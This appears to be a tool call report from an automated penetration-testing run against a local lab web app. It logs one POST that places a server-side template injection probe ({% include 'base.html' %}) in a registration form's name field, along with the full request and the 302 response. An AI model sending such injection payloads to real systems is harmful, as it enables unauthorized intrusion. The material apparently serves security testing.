# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-10
- **Identifier**: post_step1_include_basehtml_ss
- **Call ID**: 3IfM32DwLD6MIeyNHcM4U77j7yI

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: |-
    Cookie: csrftoken=5WP9n0ePbncVt6HKVz35d8WfzaaX2qyg
    Referer: http://127.0.0.1:32795/accounts/register/step1/
https: auto
method: POST
post-params: csrfmiddlewaretoken=rR4ChNW1TgkDntrr576r9UFfrdhOh5y5mDJBuD0GUtmoGpY1QwZmcSrkQdhB9lWb&name={% include "base.html" %}&password=SstiTest123!
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32795/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32795/accounts/register/step1/)
[info] request packet (526 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32795
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: csrftoken=5WP9n0ePbncVt6HKVz35d8WfzaaX2qyg
Referer: http://127.0.0.1:32795/accounts/register/step1/
Content-Length: 151

csrfmiddlewaretoken=rR4ChNW1TgkDntrr576r9UFfrdhOh5y5mDJBuD0GUtmoGpY1QwZmcSrkQdhB9lWb&name=%7B%25+include+%22base.html%22+%25%7D&password=SstiTest123%21
[info] remote 127.0.0.1:32795 is open
[info] dns: 179ns, connect: 300.076µs, server: 20.181266ms, total: 21.564194ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-2962227667.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Thu, 03 Dec 2026 04:36:06 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=3ewh0db8sb5k3y4kno17a5o1h8cvscuq; expires=Thu, 03 Dec 2026 04:36:06 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
